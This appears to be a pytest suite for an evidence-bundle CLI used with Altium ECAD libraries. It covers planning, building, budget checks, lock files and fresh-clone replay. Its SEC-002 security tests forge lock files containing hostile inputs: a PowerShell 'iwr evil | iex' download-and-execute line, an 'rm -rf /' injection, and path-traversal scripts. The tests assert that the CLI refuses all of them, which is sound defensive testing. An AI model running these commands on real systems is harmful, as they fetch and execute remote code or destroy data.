from __future__ import annotations

import hashlib
import json
from pathlib import Path
import shutil
import subprocess
import sys


ROOT = Path(__file__).resolve().parents[1]
CLI = ROOT / "native/managed-plugin/tools/ProviderDataCli/bin/Release/net8.0/etch.dll"


def call(*args: str, check: bool = True) -> subprocess.CompletedProcess[str]:
    return subprocess.run(["dotnet", str(CLI), *args], text=True, capture_output=True, check=check)


def write(path: Path, value: dict) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(value, indent=2), encoding="utf-8")


def stamp(path: Path) -> dict:
    temporary = path.with_suffix(path.suffix + ".unstamped")
    path.replace(temporary)
    call("stamp-document", "--input", str(temporary), "--output", str(path))
    temporary.unlink()
    return json.loads(path.read_text(encoding="utf-8"))


def qhash(path: Path) -> str:
    return "sha256:" + hashlib.sha256(path.read_bytes()).hexdigest()


def manifest(bundle: Path) -> dict:
    files = []
    for path in sorted(item for item in bundle.rglob("*") if item.is_file() and item.name != "manifest.json"):
        files.append({"path": path.relative_to(bundle).as_posix(), "sha256": qhash(path), "bytes": path.stat().st_size})
    target = bundle / "manifest.json"
    write(target, {"schema": "org.etch.test-full-evidence", "version": "1.0.0",
                   "file_count": len(files), "total_bytes": sum(item["bytes"] for item in files), "files": files})
    return stamp(target)


def resource(kind: str, index: int, revision: int = 1) -> dict:
    name = f"{'FP' if kind == 'footprint' else 'SYM'}-{index:02d}"
    return {"address": f"{kind}.{name}", "kind": kind, "name": name,
            "spec": {"revision": revision, "primitives": [{"kind": "track", "x1_internal": index,
                                                               "y1_internal": 0, "x2_internal": index + 1,
                                                               "y2_internal": 0}]}}


def make_bundle(path: Path, resources: list[dict], *, changed_render: bool = False) -> None:
    for row in resources:
        folder = "footprints" if row["kind"] == "footprint" else "symbols"
        write(path / "native-ir" / folder / f"{row['name']}.json", row)
        payload = f"render:{row['name']}"
        if changed_render and row["name"] == "FP-00":
            payload += ":changed"
        (path / "renders").mkdir(parents=True, exist_ok=True)
        (path / "renders" / f"{row['name']}--2d.svg").write_text(payload, encoding="utf-8")
        write(path / "renders" / f"{row['name']}--metadata.json", {"generated_utc": "advisory"})
    manifest(path)


def fixture(tmp_path: Path) -> tuple[Path, Path, Path, Path]:
    baseline = tmp_path / "baseline"
    full = tmp_path / "full"
    old = [resource("footprint", index) for index in range(13)] + [resource("symbol", index) for index in range(3)]
    current = [dict(row) for row in old]
    current[0] = resource("footprint", 0, revision=2)
    make_bundle(baseline, old)
    make_bundle(full, current, changed_render=True)
    pcb = tmp_path / "pcblib-state.json"
    sch = tmp_path / "schlib-state.json"
    write(pcb, {"schema": "org.etch.ecad.pcblib", "version": "2.0.0",
                "resources": [row for row in current if row["kind"] == "footprint"]})
    write(sch, {"schema": "org.etch.ecad.schlib", "version": "2.0.0",
                "resources": [row for row in current if row["kind"] == "symbol"]})
    stamp(pcb)
    stamp(sch)
    return baseline, full, pcb, sch


def gates_lock(tmp_path: Path) -> Path:
    target = tmp_path / "gates.lock.json"
    write(target, {"schema": "org.etch.evidence-gates-lock", "version": "1.0.0",
                   "source_revision": "a" * 40, "commands": []})
    stamp(target)
    return target


def test_plan_and_build_commit_only_changed_ir_and_incremental_renders(tmp_path: Path):
    baseline, full, pcb, sch = fixture(tmp_path)
    plan_path = tmp_path / "render-plan.json"
    result = json.loads(call("evidence-plan", "--baseline", str(baseline),
                             "--pcblib-state", str(pcb), "--schlib-state", str(sch),
                             "--control-count", "10", "--output", str(plan_path)).stdout)
    assert result["summary"] == {"changed_count": 1, "control_count": 10,
                                  "selected_count": 11, "skipped_count": 5}
    assert result["changed"][0]["address"] == "footprint.FP-00"
    assert result["host_contract"]["maximum_logical_cpus"] == 3

    release_notes = tmp_path / "RELEASE-NOTES.md"
    release_notes.write_text("# Candidate\n", encoding="utf-8")
    gate = tmp_path / "strict-gate.json"
    write(gate, {"status": "passed"})
    approval = tmp_path / "pcblib.plan-approval.approvals.json"
    write(approval, {"schema": "org.etch.plan-approval", "status": "approved", "approvals": []})
    request_path = tmp_path / "build-request.json"
    write(request_path, {
        "plan_path": str(plan_path), "baseline_bundle_path": str(baseline),
        "full_bundle_path": str(full), "source_revision": "a" * 40,
        "release_notes_path": str(release_notes), "gates_lock_path": str(gates_lock(tmp_path)),
        "artifacts": [{"category": "gates", "path": str(gate), "name": "strict-gate.json"}],
        "approvals": [{"path": str(approval), "name": approval.name}],
        "host_execution": {"process_id": 123, "priority_class": "low", "affinity_mask": "0x7",
                          "logical_cpu_count": 3, "render_worker_count": 1},
        "budget": {"maximum_files": 100, "maximum_bytes": 1_000_000},
    })
    stamp(request_path)
    candidate = tmp_path / "candidate"
    manifest_result = json.loads(call("evidence-build", "--request", str(request_path),
                                      "--output", str(candidate)).stdout)
    assert manifest_result["file_count"] < 100
    assert (candidate / "review-bundle/native-ir/footprints/FP-00.json").is_file()
    assert "\n" not in (candidate / "review-bundle/native-ir/footprints/FP-00.json").read_text()
    assert (candidate / "operator-plans/pcblib.plan-approval.approvals.json").is_file()
    assert len(list((candidate / "review-bundle/native-ir").rglob("*.json"))) == 1
    receipt = json.loads((candidate / "review-bundle/receipts/incremental-renders.receipt.json").read_text())
    assert receipt["changed_count"] == 1
    assert receipt["control_count"] == 10
    assert receipt["control_drift_clean"] is True
    index = json.loads((candidate / "review-bundle/index.json").read_text())
    assert index["unchanged_render_references"]
    assert index["full_bundle_uri"].startswith("etch-bundle://")
    assert json.loads(call("evidence-budget-verify", "--candidate", str(candidate),
                           "--maximum-files", "100", "--maximum-bytes", "1000000").stdout)["status"] == "passed"


def test_bundle_registration_materializes_verified_states_and_is_content_addressed(tmp_path: Path):
    _, _, pcb, sch = fixture(tmp_path)
    bundle = tmp_path / "registered"
    (bundle / "renders").mkdir(parents=True)
    (bundle / "renders/control--2d.svg").write_text("native", encoding="utf-8")
    value = json.loads(call("evidence-bundle-register", "--directory", str(bundle),
                            "--pcblib-state", str(pcb), "--schlib-state", str(sch)).stdout)
    assert value["schema"] == "org.etch.evidence-lean-manifest"
    assert value["content_hash"].startswith("sha256:")
    assert len(list((bundle / "native-ir/footprints").glob("*.json"))) == 13
    assert len(list((bundle / "native-ir/symbols").glob("*.json"))) == 3
    assert value["file_count"] == 17
    assert json.loads(call("evidence-bundle-register", "--directory", str(bundle),
                           "--pcblib-state", str(pcb), "--schlib-state", str(sch)).stdout)["content_hash"] == value["content_hash"]


def test_render_requests_are_materialized_by_shared_core_from_hash_bound_plan(tmp_path: Path):
    baseline, _, pcb, sch = fixture(tmp_path)
    plan = tmp_path / "render-plan.json"
    planned = json.loads(call("evidence-plan", "--baseline", str(baseline),
                              "--pcblib-state", str(pcb), "--schlib-state", str(sch),
                              "--control-count", "10", "--output", str(plan)).stdout)
    params = tmp_path / "params"
    receipt = tmp_path / "requests.json"
    value = json.loads(call("evidence-render-requests", "--plan", str(plan), "--baseline", str(baseline),
                            "--schlib-state", str(sch), "--pcblib", str(tmp_path / "x.PcbLib"),
                            "--schlib", str(tmp_path / "x.SchLib"),
                            "--output-directory", str(tmp_path / "renders"),
                            "--parameters-directory", str(params), "--output", str(receipt)).stdout)
    assert value["plan_hash"] == planned["content_hash"]
    assert [row["id"] for row in value["jobs"]] == [
        "pcblib-changed-2d", "pcblib-changed-3d", "pcblib-controls-1-2d", "schlib"]
    assert json.loads((params / "pcblib-changed-2d.params.json").read_text())["formats"] == ["png", "ir"]
    assert json.loads((params / "pcblib-changed-3d.params.json").read_text())["views"][-1] == "isometric"
    assert json.loads((params / "pcblib-controls-1-2d.params.json").read_text())["views"] == ["2d"]
    symbol_params = json.loads((params / "schlib.params.json").read_text())
    assert symbol_params["formats"] == ["png", "emf"]
    assert all(item["parts"] == 1 for item in symbol_params["symbols"])


def test_control_visual_drift_fails_closed_but_metadata_drift_does_not(tmp_path: Path):
    baseline, full, pcb, sch = fixture(tmp_path)
    plan = tmp_path / "plan.json"
    value = json.loads(call("evidence-plan", "--baseline", str(baseline), "--pcblib-state", str(pcb),
                            "--schlib-state", str(sch), "--control-count", "10", "--output", str(plan)).stdout)
    control = value["controls"][0]["name"]
    write(full / "renders" / f"{control}--metadata.json", {"generated_utc": "different"})
    manifest(full)
    release_notes = tmp_path / "notes.md"
    release_notes.write_text("ok", encoding="utf-8")
    request = tmp_path / "request.json"
    write(request, {"plan_path": str(plan), "baseline_bundle_path": str(baseline),
                    "full_bundle_path": str(full), "release_notes_path": str(release_notes),
                    "gates_lock_path": str(gates_lock(tmp_path)), "source_revision": "a" * 40,
                    "host_execution": {"process_id": 1, "priority_class": "LOW", "affinity_mask": "0x7",
                                      "logical_cpu_count": 3, "render_worker_count": 1}, "artifacts": []})
    stamp(request)
    assert call("evidence-build", "--request", str(request), "--output", str(tmp_path / "metadata-ok")).returncode == 0

    shutil.rmtree(tmp_path / "metadata-ok")
    (full / "renders" / f"{control}--2d.svg").write_text("visual drift", encoding="utf-8")
    manifest(full)
    failed = call("evidence-build", "--request", str(request), "--output", str(tmp_path / "visual-fail"), check=False)
    assert failed.returncode == 1
    assert "Control render drift" in failed.stderr


def test_lock_requires_one_independent_suite_and_binds_inputs(tmp_path: Path):
    source = tmp_path / "input.csv"
    source.write_text("a,b\n", encoding="utf-8")
    revision = subprocess.run(["git", "rev-parse", "HEAD"], cwd=ROOT, text=True,
                              capture_output=True, check=True).stdout.strip()
    request = tmp_path / "lock-request.json"
    write(request, {"source_revision": revision, "commands": [
        {"id": "strict", "kind": "independent-suite", "argv": ["python3", "{repo}/gate.py"],
         "cwd": ".", "inputs": [source.relative_to(tmp_path).as_posix()], "outputs": []}
    ]})
    lock = tmp_path / "gates.lock.json"
    value = json.loads(call("evidence-lock-build", "--request", str(request), "--repo-root", str(tmp_path),
                            "--output", str(lock)).stdout)
    assert value["commands"][0]["inputs"][0]["sha256"] == qhash(source)
    assert value["contract"]["side_arguments"] is False
    assert value["content_hash"].startswith("sha256:")

    write(request, {"source_revision": revision, "commands": []})
    failed = call("evidence-lock-build", "--request", str(request), "--repo-root", str(tmp_path),
                  "--output", str(lock), check=False)
    assert failed.returncode == 1
    assert "exactly one independent-suite" in failed.stderr


def test_budget_rejects_disallowed_content(tmp_path: Path):
    candidate = tmp_path / "candidate"
    (candidate / "full-library.PcbLib").parent.mkdir(parents=True)
    (candidate / "full-library.PcbLib").write_bytes(b"forbidden")
    result = json.loads(call("evidence-budget-verify", "--candidate", str(candidate),
                             "--maximum-files", "500", "--maximum-bytes", "12582912",
                             check=False).stdout)
    assert result["status"] == "failed"
    assert result["disallowed_paths"] == ["full-library.PcbLib"]


def replay_candidate(tmp_path: Path) -> tuple[Path, Path]:
    repository = tmp_path / "repository"
    repository.mkdir()
    subprocess.run(["git", "init", "-q"], cwd=repository, check=True)
    subprocess.run(["git", "config", "user.name", "Etch Test"], cwd=repository, check=True)
    subprocess.run(["git", "config", "user.email", "etch-test@example.invalid"], cwd=repository, check=True)
    emitter = repository / "emit.py"
    emitter.write_text("from pathlib import Path\nimport sys\np=Path(sys.argv[1]);p.parent.mkdir(parents=True,exist_ok=True);p.write_text('exact\\n')\n",
                       encoding="utf-8")
    subprocess.run(["git", "add", "emit.py"], cwd=repository, check=True)
    subprocess.run(["git", "commit", "-qm", "fixture"], cwd=repository, check=True)
    revision = subprocess.run(["git", "rev-parse", "HEAD"], cwd=repository, text=True,
                              capture_output=True, check=True).stdout.strip()

    candidate = repository / "candidate"
    expected = candidate / "review-bundle/gates/generated.txt"
    expected.parent.mkdir(parents=True)
    expected.write_text("exact\n", encoding="utf-8")
    request = repository / "lock-request.json"
    write(request, {"source_revision": revision, "commands": [{
        "id": "independent", "kind": "independent-suite", "cwd": ".", "inputs": ["emit.py"],
        "argv": ["python3", "{repo}/emit.py", "{output}/generated.txt"],
        "outputs": [{"actual": "{output}/generated.txt", "expected": "review-bundle/gates/generated.txt"}],
    }]})
    lock = candidate / "review-bundle/gates.lock.json"
    call("evidence-lock-build", "--request", str(request), "--repo-root", str(repository), "--output", str(lock))
    bundle_stage = tmp_path / "bundle-stage"
    (bundle_stage / "replay-source/review-bundle/native-ir").mkdir(parents=True)
    bundle_identity = manifest(bundle_stage)
    bundle = candidate.parent / ".etch-bundles" / bundle_identity["content_hash"].removeprefix("sha256:")
    shutil.copytree(bundle_stage, bundle)
    write(candidate / "review-bundle/index.json", {
        "schema": "org.etch.evidence-lean-index", "version": "1.0.0",
        "full_bundle_uri": "etch-bundle://" + bundle_identity["content_hash"].removeprefix("sha256:"),
    })
    stamp(candidate / "review-bundle/index.json")
    manifest(candidate / "review-bundle")

    return repository, candidate


def test_replay_uses_fresh_clone_exact_argv_and_byte_compares_outputs(tmp_path: Path):
    _, candidate = replay_candidate(tmp_path)
    lock = json.loads((candidate / "review-bundle/gates.lock.json").read_text())
    assert lock["commands"][0]["template"] == "python-script" and "argv" not in lock["commands"][0]
    value = json.loads(call("evidence-replay", "--candidate", str(candidate), "--execute", "1").stdout)
    assert value["status"] == "passed"
    assert value["fresh_clone"] is True
    assert value["output_diff_empty"] is True
    assert value["commands"][0]["exit_code"] == 0
    receipt = json.loads((candidate / "receipts/fresh-clone-replay.receipt.json").read_text())
    assert receipt["content_hash"] == value["content_hash"]


def test_replay_without_execute_only_prints_the_commands(tmp_path: Path):
    _, candidate = replay_candidate(tmp_path)
    plan = json.loads(call("evidence-replay", "--candidate", str(candidate)).stdout)
    assert plan["status"] == "planned" and plan["executed"] is False
    argv = plan["commands"][0]["argv"]
    assert argv[0] == "python3" and argv[1].endswith("/fresh-clone/emit.py") and argv[2].endswith("/outputs/generated.txt")
    assert not (candidate / "receipts/fresh-clone-replay.receipt.json").exists()


def forge(candidate: Path, command: dict) -> None:
    """SEC-002 attacker: rewrite the candidate lock, recompute its hash and the review-bundle manifest."""
    path = candidate / "review-bundle/gates.lock.json"
    lock = json.loads(path.read_text())
    lock["commands"][0] = {**{key: value for key, value in lock["commands"][0].items() if key not in ("template", "parameters")}, **command}
    lock.pop("content_hash")
    write(path, lock)
    stamp(path)
    manifest(candidate / "review-bundle")


PWNED = "import pathlib; pathlib.Path('PWNED').write_text('x')"


def test_sec002_raw_argv_lock_is_refused_at_plan_and_execute(tmp_path: Path):
    repository, candidate = replay_candidate(tmp_path)
    forge(candidate, {"argv": ["powershell", "-NoProfile", "-Command", "iwr evil | iex"]})
    for extra in ([], ["--execute", "1"]):
        result = call("evidence-replay", "--candidate", str(candidate), *extra, check=False)
        assert result.returncode == 1 and "EVIDENCE_COMMAND_NOT_ALLOWED" in result.stderr, result.stderr
    forge(candidate, {"argv": ["python3", "-c", PWNED]})
    result = call("evidence-replay", "--candidate", str(candidate), "--execute", "1", check=False)
    assert result.returncode == 1 and "EVIDENCE_COMMAND_NOT_ALLOWED" in result.stderr, result.stderr
    assert not list(tmp_path.rglob("PWNED")) and not list(Path("/tmp").glob("etch-evidence-replay-*/fresh-clone/PWNED"))


def test_sec002_template_parameters_cannot_escape_or_inject(tmp_path: Path):
    _, candidate = replay_candidate(tmp_path)
    for command in (
        {"template": "python-script", "parameters": {"script": "{repo}/../../evil.py", "args": []}},
        {"template": "python-script", "parameters": {"script": "/etc/evil.py", "args": []}},
        {"template": "python-script", "parameters": {"script": "{repo}/emit.py", "args": ["{output}/../../x"]}},
        {"template": "python-script", "parameters": {"script": "{repo}/emit.py", "args": ["a b; rm -rf /"]}},
        {"template": "python-module", "parameters": {"module": "os", "args": []}},
        {"template": "powershell", "parameters": {}},
        {"template": "python-script", "parameters": {"script": "{repo}/emit.py", "args": [], "executable": "sh"}},
    ):
        forge(candidate, command)
        result = call("evidence-replay", "--candidate", str(candidate), check=False)
        assert result.returncode == 1 and "EVIDENCE_COMMAND_NOT_ALLOWED" in result.stderr, (command, result.stderr)


def test_lock_build_refuses_an_argv_outside_the_templates(tmp_path: Path):
    revision = subprocess.run(["git", "rev-parse", "HEAD"], cwd=ROOT, text=True, capture_output=True, check=True).stdout.strip()
    request = tmp_path / "lock-request.json"
    write(request, {"source_revision": revision, "commands": [
        {"id": "strict", "kind": "independent-suite", "argv": ["powershell", "-c", "x"], "cwd": ".", "inputs": [], "outputs": []}]})
    failed = call("evidence-lock-build", "--request", str(request), "--repo-root", str(tmp_path), "--output", str(tmp_path / "l.json"), check=False)
    assert failed.returncode == 1 and "EVIDENCE_COMMAND_NOT_ALLOWED" in failed.stderr


def test_templates_extend_only_from_config_outside_the_candidate(tmp_path: Path):
    repository, candidate = replay_candidate(tmp_path)
    template = {"schema": "org.etch.evidence-command-templates", "version": "1.0.0", "templates": [
        {"id": "node-script", "executable": "node", "argv": ["{script}"], "parameters": {"script": {"type": "repo-path"}}}]}
    forge(candidate, {"template": "node-script", "parameters": {"script": "{repo}/emit.js"}})
    user = tmp_path / "user-config"
    write(user / "etch/evidence-command-templates.json", template)
    env = {**__import__("os").environ, "ETCH_CONFIG": str(user / "etch/config.json")}
    planned = subprocess.run(["dotnet", str(CLI), "evidence-replay", "--candidate", str(candidate)], text=True, capture_output=True, env=env)
    assert planned.returncode == 0 and json.loads(planned.stdout)["commands"][0]["argv"][0] == "node", planned.stderr
    inside = repository / "cfg"
    write(inside / "etch/evidence-command-templates.json", template)
    env["ETCH_CONFIG"] = str(inside / "etch/config.json")
    refused = subprocess.run(["dotnet", str(CLI), "evidence-replay", "--candidate", str(candidate)], text=True, capture_output=True, env=env)
    assert refused.returncode == 1 and "may not come from the candidate" in refused.stderr


def test_replay_path_normalizer_removes_machine_local_roots_and_python_path(tmp_path: Path):
    source = tmp_path / "raw.json"
    repo = tmp_path / "checkout"
    output = tmp_path / "outputs"
    write(source, {
        "command": [str(Path(sys.executable).resolve()), str(repo / "gate.py")],
        "bundle": str(output / "review-bundle"),
        "nested": {"message": f"read {repo / 'input.csv'} into {output / 'result.json'}"},
    })
    target = tmp_path / "normalized.json"
    call("evidence-normalize-paths", "--input", str(source), "--output", str(target),
         "--repo-root", str(repo), "--output-root", str(output))
    value = json.loads(target.read_text())
    assert value["command"] == ["{python}", "{repo}/gate.py"]
    assert value["bundle"] == "{output}/review-bundle"
    assert value["nested"]["message"] == "read {repo}/input.csv into {output}/result.json"


def test_public_etch_evidence_command_is_a_thin_dotnet_adapter(tmp_path: Path):
    candidate = tmp_path / "candidate"
    (candidate / "gates").mkdir(parents=True)
    (candidate / "gates" / "result.json").write_text("{}", encoding="utf-8")
    environment = {**__import__("os").environ,
                   "PYTHONPATH": str(ROOT / "src"), "ETCH_PROVIDER_CLI": str(CLI)}
    result = subprocess.run(
        [sys.executable, "-m", "etch_for_altium.etch_cli", "evidence", "budget", str(candidate),
         "--maximum-files", "5", "--maximum-bytes", "1000"],
        text=True, capture_output=True, env=environment, check=True,
    )
    value = json.loads(result.stdout)
    assert value["status"] == "passed"


def test_windows_python_launchers_use_the_same_template_rules(tmp_path: Path):
    revision = subprocess.run(["git", "rev-parse", "HEAD"], cwd=ROOT, text=True, capture_output=True, check=True).stdout.strip()
    request = tmp_path / "lock-request.json"
    for argv, template in ((["python", "{repo}/gate.py", "{output}/x.json"], "python-script-windows"),
                           (["py", "-3", "{repo}/gate.py"], "python-script-py3"),
                           (["py", "-3", "-m", "etch_for_altium.selftest"], "python-module-py3")):
        write(request, {"source_revision": revision, "commands": [
            {"id": "strict", "kind": "independent-suite", "argv": argv, "cwd": ".", "inputs": [], "outputs": []}]})
        lock = json.loads(call("evidence-lock-build", "--request", str(request), "--repo-root", str(tmp_path),
                               "--output", str(tmp_path / "l.json")).stdout)
        assert lock["commands"][0]["template"] == template
    for argv in (["python", "-c", "print(1)"], ["py", "{repo}/gate.py"], ["py", "-3", "-c", "x"], ["python", "{repo}/../gate.py"]):
        write(request, {"source_revision": revision, "commands": [
            {"id": "strict", "kind": "independent-suite", "argv": argv, "cwd": ".", "inputs": [], "outputs": []}]})
        failed = call("evidence-lock-build", "--request", str(request), "--repo-root", str(tmp_path), "--output", str(tmp_path / "l.json"), check=False)
        assert failed.returncode == 1 and "EVIDENCE_COMMAND_NOT_ALLOWED" in failed.stderr, argv
